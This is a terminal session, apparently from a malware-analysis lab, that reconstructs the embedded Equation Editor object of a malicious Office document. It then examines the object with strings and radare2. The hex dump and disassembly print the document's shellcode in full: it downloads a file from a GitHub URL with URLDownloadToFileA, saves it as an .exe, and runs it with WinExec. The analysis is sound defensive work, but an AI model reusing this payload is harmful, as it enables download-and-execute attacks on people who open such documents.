x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x12\x00\x02\x01\x01\x00\x00\x00\x03\x00\x00\x00\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00f\x00\x00\x00\x00\x00\x00\x00\x03\x00O\x00b\x00j\x00I\x00n\x00f\x00o\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x12\x00\x02\x01\xff\xff\xff\xff\x04\x00\x00\x00\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00\x00\xfe\xff\xff\xff\x02\x00\x00\x00\xfe\xff\xff\xff\xfe\xff\xff\xff\x05\x00\x00\x00\x06\x00\x00\x00\x07\x00\x00\x00\x08\x00\x00\x00\t\x00\x00\x00\n\x00\x00\x00\x0b\x00\x00\x00\x0c\x00\x00\x00\r\x00\x00\x00\x0e\x00\x00\x00\xfe\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x01\x00\x00\x02\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\xfe\xff\x03\n\x00\x00\xff\xff\xff\xff\x02\xce\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F\x17\x00\x00\x00Microsoft Equation 3.0\x00\x0c\x00\x00\x00DS Equation\x00\x0b\x00\x00\x00Equation.3\x00\xf49\xb2q\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
>>> open("temp.bin", "wb").write(_)
2339
>>> b16decode('1c0000000200a8c3990200000000000048905d006c9c5b0000000000030101030a0a01085a5ab844eb7112ba7856341231d08b088b098b096683c13cffe190909090909090909090909090909090909090901421400000009090909090909090909090909090909090909090909090909090909090909090909090909090909033c9648b41308b400c8b7014ad96ad8b58108b533c03d38b527803d38b722003f333c941ad03c381384765745075f4817804726f634175eb8178086464726575e28b722403f3668b0c4e498b721c03f38b148e03d333c951682e65786568433a5c6f5352516861727941684c696272684c6f61645453ffd283c40c59505166b94500710075006100740069006F006E0020004E00610074006900760065000000000000000000000000000000000000000000000000000000000000000000000020000200FFFFFFFFFFFFFFFFFFFFFFFF00000000000000000000000000000000000000000000000000000000000000000000000004000000B5020000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000FFFFFFFFFFFFFFFFFFFFFFFF0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000FFFFFFFFFFFFFFFFFFFFFFFF0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000FFFFFFFFFFFFFFFFFFFFFFFF0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000006c6c51686f6e2e646875726c6d54ffd083c4108b54240433c95166b965415133c9686f46696c686f616454686f776e6c6855524c445450ffd233c98d542424515152eb4751ffd083c41c33c95a5b5352516878656361884c24036857696e455453ffd26a058d4c241851ffd083c40c5a5b6865737361836c2403616850726f6368457869745453ffd2ffd0e8b4ffffff68747470733a2f2f7261772e67697468756275736572636f6e74656e742e636f6d2f6163636964656e74616c726562656c2f6163636964656e74616c726562656c2e636f6d2f67682d70616765732f7468656d652f696d616765732f746573742e706e6700000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000'.upper())
b'\x1c\x00\x00\x00\x02\x00\xa8\xc3\x99\x02\x00\x00\x00\x00\x00\x00H\x90]\x00l\x9c[\x00\x00\x00\x00\x00\x03\x01\x01\x03\n\n\x01\x08ZZ\xb8D\xebq\x12\xbaxV4\x121\xd0\x8b\x08\x8b\t\x8b\tf\x83\xc1<\xff\xe1\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x14!@\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x903\xc9d\x8bA0\x8b@\x0c\x8bp\x14\xad\x96\xad\x8bX\x10\x8bS<\x03\xd3\x8bRx\x03\xd3\x8br \x03\xf33\xc9A\xad\x03\xc3\x818GetPu\xf4\x81x\x04rocAu\xeb\x81x\x08ddreu\xe2\x8br$\x03\xf3f\x8b\x0cNI\x8br\x1c\x03\xf3\x8b\x14\x8e\x03\xd33\xc9Qh.exehC:\\oSRQharyAhLibrhLoadTS\xff\xd2\x83\xc4\x0cYPQf\xb9E\x00q\x00u\x00a\x00t\x00i\x00o\x00n\x00 \x00N\x00a\x00t\x00i\x00v\x00e\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00 \x00\x02\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x00\x00\xb5\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00llQhon.dhurlmT\xff\xd0\x83\xc4\x10\x8bT$\x043\xc9Qf\xb9eAQ3\xc9hoFilhoadThownlhURLDTP\xff\xd23\xc9\x8dT$$QQR\xebGQ\xff\xd0\x83\xc4\x1c3\xc9Z[SRQhxeca\x88L$\x03hWinETS\xff\xd2j\x05\x8dL$\x18Q\xff\xd0\x83\xc4\x0cZ[hessa\x83l$\x03ahProchExitTS\xff\xd2\xff\xd0\xe8\xb4\xff\xff\xffhttps://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
>>> open("temp.bin", "ab").write(_)
1205
>>> b16decode('0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000105000000000000'.upper())
b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x05\x00\x00\x00\x00\x00\x00'
>>> open("temp.bin", "ab").write(_)
83
>>> exit()

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ file temp.bin
temp.bin: locale data table

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ strings temp.bin
Equation.3
Microsoft Equation 3.0
DS Equation
Equation.3
8GetPu
rocAu
ddreu
Qh.exehC:\oSRQharyAhLibrhLoadTS
YPQf
llQhon.dhurlmT
eAQ3
hoFilhoadThownlhURLDTP
T$$QQR
Z[SRQhxeca
hWinETS
Z[hessa
ahProchExitTS
https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ strings -eb temp.bin
oot Entry
CompObj
ObjInfo
quation Native

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ r2 -a 'x86' -b 32 temp.bin
[0x00000000]> aaaa
INFO: Analyze all flags starting with sym. and entry0 (aa)
INFO: Analyze imports (af@@@i)
INFO: Analyze symbols (af@@@s)
INFO: Analyze all functions arguments/locals (afva@@@F)
INFO: Analyze function calls (aac)
INFO: find and analyze function preludes (aap)
INFO: Analyze len bytes of instructions for references (aar)
INFO: Finding and parsing C++ vtables (avrr)
INFO: Analyzing methods (af @@ method.*)
INFO: Recovering local variables (afva@@@F)
INFO: Type matching analysis for all functions (aaft)
INFO: Propagate noreturn information (aanr)
INFO: Scanning for strings constructed in code (/azs)
INFO: Enable anal.types.constraint for experimental type propagation
[0x00000000]> agC
┌──────┐
│      │
│┌────────────────────┐
││  fcn.00000c67      │
│└────────────────────┘
│      t
│      │
└──────┘
[0x00000000]> pdf
            ;-- oeax:
            ;-- eax:
            ;-- ebx:
            ;-- ecx:
            ;-- edx:
            ;-- esi:
            ;-- edi:
            ;-- eip:
            ;-- eflags:
┌ 105: fcn.00000000 ();
│           0x00000000      010500000200   add dword [0x20000], eax    ; [0x20000:4]=-1
│           0x00000006      0000           add byte [eax], al
│           0x00000008      0b00           or eax, dword [eax]
│           0x0000000a      0000           add byte [eax], al
│           0x0000000c      45             inc ebp
│       ┌─< 0x0000000d      7175           jno 0x84
│       │   0x0000000f      61             popal
│      ┌──< 0x00000010      7469           je 0x7b
│      ││   0x00000012      6f             outsd dx, dword [esi]
│      ││   0x00000013      6e             outsb dx, byte [esi]
│      ││   0x00000014      2e3300         xor eax, dword cs:[eax]
│      ││   0x00000017      0000           add byte [eax], al
│      ││   0x00000019      0000           add byte [eax], al
│      ││   0x0000001b      0000           add byte [eax], al
│      ││   0x0000001d      0000           add byte [eax], al
│      ││   0x0000001f      000e           add byte [esi], cl
│      ││   0x00000021      0000           add byte [eax], al
│      ││   0x00000023      d0cf           ror bh, 1
│      ││   0x00000025      11e0           adc eax, esp
│      ││   0x00000027      a1b11ae100     mov eax, dword [0xe11ab1]   ; [0xe11ab1:4]=-1
│      ││   0x0000002c      0000           add byte [eax], al
│      ││   0x0000002e      0000           add byte [eax], al
│      ││   0x00000030      0000           add byte [eax], al
│      ││   0x00000032      0000           add byte [eax], al
│      ││   0x00000034      0000           add byte [eax], al
│      ││   0x00000036      0000           add byte [eax], al
│      ││   0x00000038      0000           add byte [eax], al
│      ││   0x0000003a      003e           add byte [esi], bh
│      ││   ; DATA XREF from fcn.00000000 @ +0x95b(r)
│      ││   0x0000003c      0003           add byte [ebx], al
│      ││   0x0000003e      00fe           add dh, bh
│      ││   0x00000040      ff09           dec dword [ecx]
│      ││   0x00000042      0006           add byte [esi], al
│      ││   0x00000044      0000           add byte [eax], al
│      ││   0x00000046      0000           add byte [eax], al
│      ││   0x00000048      0000           add byte [eax], al
│      ││   0x0000004a      0000           add byte [eax], al
│      ││   0x0000004c      0000           add byte [eax], al
│      ││   0x0000004e      0001           add byte [ecx], al
│      ││   0x00000050      0000           add byte [eax], al
│      ││   0x00000052      0001           add byte [ecx], al
│      ││   0x00000054      0000           add byte [eax], al
│      ││   0x00000056      0000           add byte [eax], al
│      ││   0x00000058      0000           add byte [eax], al
│      ││   0x0000005a      0000           add byte [eax], al
│      ││   0x0000005c      1000           adc byte [eax], al
│      ││   0x0000005e      0002           add byte [edx], al
│      ││   0x00000060      0000           add byte [eax], al
│      ││   0x00000062      0001           add byte [ecx], al
│      ││   0x00000064      0000           add byte [eax], al
│      ││   0x00000066      00fe           add dh, bh
└      ││   0x00000068      ff             invalid
[0x00000000]> s 2339
[0x00000923]> aaaa
INFO: Analyze all flags starting with sym. and entry0 (aa)
INFO: Analyze imports (af@@@i)
INFO: Analyze symbols (af@@@s)
INFO: Analyze all functions arguments/locals (afva@@@F)
INFO: Analyze function calls (aac)
INFO: find and analyze function preludes (aap)
INFO: Analyze len bytes of instructions for references (aar)
INFO: Finding and parsing C++ vtables (avrr)
INFO: Analyzing methods (af @@ method.*)
INFO: Recovering local variables (afva@@@F)
INFO: Type matching analysis for all functions (aaft)
INFO: Propagate noreturn information (aanr)
INFO: Scanning for strings constructed in code (/azs)
INFO: Enable anal.types.constraint for experimental type propagation
[0x00000923]> pdf
            ;-- eip:
┌ 62: fcn.00000923 ();
│           0x00000923      1c00           sbb al, 0
│           0x00000925      0000           add byte [eax], al
│           0x00000927      0200           add al, byte [eax]
│           0x00000929      a8c3           test al, 0xc3               ; 195
│           0x0000092b      99             cdq
│           0x0000092c      0200           add al, byte [eax]
│           0x0000092e      0000           add byte [eax], al
│           0x00000930      0000           add byte [eax], al
│           0x00000932      004890         add byte [eax - 0x70], cl
│           0x00000935      5d             pop ebp
│           0x00000936      006c9c5b       add byte [esp + ebx*4 + 0x5b], ch
│           0x0000093a      0000           add byte [eax], al
│           0x0000093c      0000           add byte [eax], al
│           0x0000093e      0003           add byte [ebx], al
│           0x00000940      0101           add dword [ecx], eax
│           0x00000942      030a           add ecx, dword [edx]
│           0x00000944      0a01           or al, byte [ecx]
│           0x00000946      085a5a         or byte [edx + 0x5a], bl
│           0x00000949      b844eb7112     mov eax, 0x1271eb44
│           0x0000094e      ba78563412     mov edx, 0x12345678         ; 'xV4\x12'
│           0x00000953      31d0           xor eax, edx
│           0x00000955      8b08           mov ecx, dword [eax]
│           0x00000957      8b09           mov ecx, dword [ecx]
│           0x00000959      8b09           mov ecx, dword [ecx]
│           0x0000095b      6683c13c       add cx, 0x3c
└           0x0000095f      ffe1           jmp ecx
[0x00000923]> s 3544
[0x00000dd8]> pdf
            ; CALL XREF from fcn.00000c67 @ 0xcae(x)
┌ 720: fcn.00000c67 (signed int arg_61h, int32_t arg_3h_2, int32_t arg_3h, int32_t arg_18h);
│           ; arg signed int arg_61h @ ebp+0x61
│           ; arg int32_t arg_3h_2 @ esp+0x17
│           ; arg int32_t arg_3h @ esp+0x1b
│           ; arg int32_t arg_18h @ esp+0x20
│           0x00000c67      51             push ecx
│           0x00000c68      ffd0           call eax
│           0x00000c6a      83c41c         add esp, 0x1c
│           0x00000c6d      33c9           xor ecx, ecx
│           0x00000c6f      5a             pop edx
│           0x00000c70      5b             pop ebx
│           0x00000c71      53             push ebx
│           0x00000c72      52             push edx
│           0x00000c73      51             push ecx
│           0x00000c74      6878656361     push 0x61636578             ; 'xeca'
│           0x00000c79      884c2403       mov byte [arg_3h], cl
│           0x00000c7d      6857696e45     push 0x456e6957             ; 'WinE'
│           0x00000c82      54             push esp
│           0x00000c83      53             push ebx
│           0x00000c84      ffd2           call edx
│           0x00000c86      6a05           push 5
│           0x00000c88      8d4c2418       lea ecx, [arg_18h]
│           0x00000c8c      51             push ecx
│           0x00000c8d      ffd0           call eax
│           0x00000c8f      83c40c         add esp, 0xc
│           0x00000c92      5a             pop edx
│           0x00000c93      5b             pop ebx
│           0x00000c94      6865737361     push 0x61737365             ; 'essa'
│           0x00000c99      836c240361     sub dword [arg_3h_2], 0x61  ; [0x61:4]=0x10000
│           0x00000c9e      6850726f63     push 0x636f7250             ; 'Proc' ; int32_t arg_18h
│           0x00000ca3      6845786974     push 0x74697845             ; 'Exit' ; int32_t arg_3h
│           0x00000ca8      54             push esp                    ; int32_t arg_3h_2
│           0x00000ca9      53             push ebx                    ; signed int arg_61h
│           0x00000caa      ffd2           call edx
│           0x00000cac      ffd0           call eax
│           ; CODE XREF from fcn.00000923 @ +0x342(x)
│           0x00000cae      e8b4ffffff     call fcn.00000c67
│           0x00000cb3      6874747073     push 0x73707474             ; 'ttps'
│           0x00000cb8      3a2f           cmp ch, byte [edi]
│           0x00000cba      2f             das
│       ┌─< 0x00000cbb      7261           jb 0xd1e
│      ┌──< 0x00000cbd      772e           ja 0xced
│      ││   0x00000cbf      6769746875..   imul esi, dword [si + 0x68], 0x73756275
│     ┌───< 0x00000cc7      657263         jb 0xd2d
│     │││   0x00000cca      6f             outsd dx, dword [esi]
│     │││   0x00000ccb      6e             outsb dx, byte [esi]
│    ┌────< 0x00000ccc      7465           je 0xd33
│    ││││   0x00000cce      6e             outsb dx, byte [esi]
│   ┌─────< 0x00000ccf      742e           je 0xcff
│   │││││   0x00000cd1      636f6d         arpl word [edi + 0x6d], bp
│   │││││   0x00000cd4      2f             das
│   │││││   0x00000cd5      61             popal
│   │││││   0x00000cd6      636369         arpl word [ebx + 0x69], sp
│   │││││   0x00000cd9      64656e         outsb dx, byte gs:[esi]
│  ┌──────< 0x00000cdc      7461           je 0xd3f
│  ││││││   0x00000cde      6c             insb byte es:[edi], dx
│ ┌───────< 0x00000cdf      7265           jb 0xd46
│ │││││││   0x00000ce1      62656c         bound esp, qword [ebp + 0x6c]
│ │││││││   0x00000ce4      2f             das
│ │││││││   0x00000ce5      61             popal
│ │││││││   0x00000ce6      636369         arpl word [ebx + 0x69], sp
│ │││││││   0x00000ce9      64656e         outsb dx, byte gs:[esi]
│ ────────< 0x00000cec  ~   7461           je 0xd4f
│ │││││││   ; CODE XREF from fcn.00000c67 @ 0xcbd(x)
│ │││││└──> 0x00000ced      61             popal
│ │││││ │   0x00000cee      6c             insb byte es:[edi], dx
│ │││││┌──< 0x00000cef      7265           jb 0xd56
│ │││││││   0x00000cf1      62656c         bound esp, qword [ebp + 0x6c]
│ │││││││   0x00000cf4      2e636f6d       arpl word cs:[edi + 0x6d], bp
│ │││││││   0x00000cf8      2f             das
│ │││││││   0x00000cf9      67682d706167   push 0x6761702d             ; '-pag'
│ │││││││   ; CODE XREF from fcn.00000c67 @ 0xccf(x)
│ ──└─────> 0x00000cff      65732f         jae 0xd31
│ ││┌─────< 0x00000d02      7468           je 0xd6c
│ │││││││   0x00000d04      656d           insd dword es:[edi], dx
│ │││││││   0x00000d06      652f           das
│ │││││││   0x00000d08      696d616765..   imul ebp, dword [arg_61h], 0x2f736567
│ ────────< 0x00000d0f      7465           je 0xd76
│ ────────< 0x00000d11      7374           jae 0xd87
│ ────────< 0x00000d13      2e706e         jo 0xd84
│ │││││││   0x00000d16      670000         add byte [bx + si], al
│ │││││││   0x00000d19      0000           add byte [eax], al
│ │││││││   0x00000d1b      0000           add byte [eax], al
│ │││││││   0x00000d1d  ~   0000           add byte [eax], al
│ │││││││   ; CODE XREF from fcn.00000c67 @ 0xcbb(x)
│ ││││││└─> 0x00000d1e      0000           add byte [eax], al
│ ││││││    0x00000d20      0000           add byte [eax], al
│ ││││││    0x00000d22      0000           add byte [eax], al
│ ││││││    0x00000d24      0000           add byte [eax], al
│ ││││││    0x00000d26      0000           add byte [eax], al
│ ││││││    0x00000d28      0000           add byte [eax], al
│ ││││││    0x00000d2a      0000           add byte [eax], al
│ ││││││    0x00000d2c  ~   0000           add byte [eax], al
│ ││││││    ; CODE XREF from fcn.00000c67 @ 0xcc7(x)
│ ││││└───> 0x00000d2d      0000           add byte [eax], al
│ ││││ │    0x00000d2f      0000           add byte [eax], al
│ ││││ │    ; CODE XREF from fcn.00000c67 @ 0xcff(x)
│ ────────> 0x00000d31      0000           add byte [eax], al
│ ││││ │    ; CODE XREF from fcn.00000c67 @ 0xccc(x)
│ │││└────> 0x00000d33      0000           add byte [eax], al
│ │││  │    0x00000d35      0000           add byte [eax], al
│ │││  │    0x00000d37      0000           add byte [eax], al
│ │││  │    0x00000d39      0000           add byte [eax], al
│ │││  │    0x00000d3b      0000           add byte [eax], al
│ │││  │    0x00000d3d      0000           add byte [eax], al
│ │││  │    ; CODE XREF from fcn.00000c67 @ 0xcdc(x)
│ │└──────> 0x00000d3f      0000           add byte [eax], al
│ │ │  │    0x00000d41      0000           add byte [eax], al
│ │ │  │    0x00000d43      0000           add byte [eax], al
│ │ │  │    0x00000d45  ~   0000           add byte [eax], al
│ │ │  │    ; CODE XREF from fcn.00000c67 @ 0xcdf(x)
│ └───────> 0x00000d46      0000           add byte [eax], al
│   │  │    0x00000d48      0000           add byte [eax], al
│   │  │    0x00000d4a      0000           add byte [eax], al
│   │  │    0x00000d4c      0000           add byte [eax], al
│   │  │    0x00000d4e  ~   0000           add byte [eax], al
│   │  │    ; CODE XREF from fcn.00000c67 @ 0xcec(x)
│ ────────> 0x00000d4f      0000           add byte [eax], al
│   │  │    0x00000d51      0000           add byte [eax], al
│   │  │    0x00000d53      0000           add byte [eax], al
│   │  │    0x00000d55  ~   0000           add byte [eax], al
│   │  │    ; CODE XREF from fcn.00000c67 @ 0xcef(x)
│   │  └──> 0x00000d56      0000           add byte [eax], al
│   │       0x00000d58      0000           add byte [eax], al
│   │       0x00000d5a      0000           add byte [eax], al
│   │       0x00000d5c      0000           add byte [eax], al
│   │       0x00000d5e      0000           add byte [eax], al
│   │       0x00000d60      0000           add byte [eax], al
│   │       0x00000d62      0000           add byte [eax], al
│   │       0x00000d64      0000           add byte [eax], al
│   │       0x00000d66      0000           add byte [eax], al
│   │       0x00000d68      0000           add byte [eax], al
│   │       0x00000d6a      0000           add byte [eax], al
│   │       ; CODE XREF from fcn.00000c67 @ 0xd02(x)
│   └─────> 0x00000d6c      0000           add byte [eax], al
│           0x00000d6e      0000           add byte [eax], al
│           0x00000d70      0000           add byte [eax], al
│           0x00000d72      0000           add byte [eax], al
│           0x00000d74      0000           add byte [eax], al
│           ; CODE XREF from fcn.00000c67 @ 0xd0f(x)
│ ────────> 0x00000d76      0000           add byte [eax], al
│           0x00000d78      0000           add byte [eax], al
│           0x00000d7a      0000           add byte [eax], al
│           0x00000d7c      0000           add byte [eax], al
│           0x00000d7e      0000           add byte [eax], al
│           0x00000d80      0000           add byte [eax], al
│           0x00000d82      0000           add byte [eax], al
│           ; CODE XREF from fcn.00000c67 @ 0xd13(x)
│ ────────> 0x00000d84      0000           add byte [eax], al
│           0x00000d86  ~   0000           add byte [eax], al
│           ; CODE XREF from fcn.00000c67 @ 0xd11(x)
│ ────────> 0x00000d87      0000           add byte [eax], al
│           0x00000d89      0000           add byte [eax], al
│           0x00000d8b      0000           add byte [eax], al
│           0x00000d8d      0000           add byte [eax], al
│           0x00000d8f      0000           add byte [eax], al
│           0x00000d91      0000           add byte [eax], al
│           0x00000d93      0000           add byte [eax], al
│           0x00000d95      0000           add byte [eax], al
│           0x00000d97      0000           add byte [eax], al
│           0x00000d99      0000           add byte [eax], al
│           0x00000d9b      0000           add byte [eax], al
│           0x00000d9d      0000           add byte [eax], al
│           0x00000d9f      0000           add byte [eax], al
│           0x00000da1      0000           add byte [eax], al
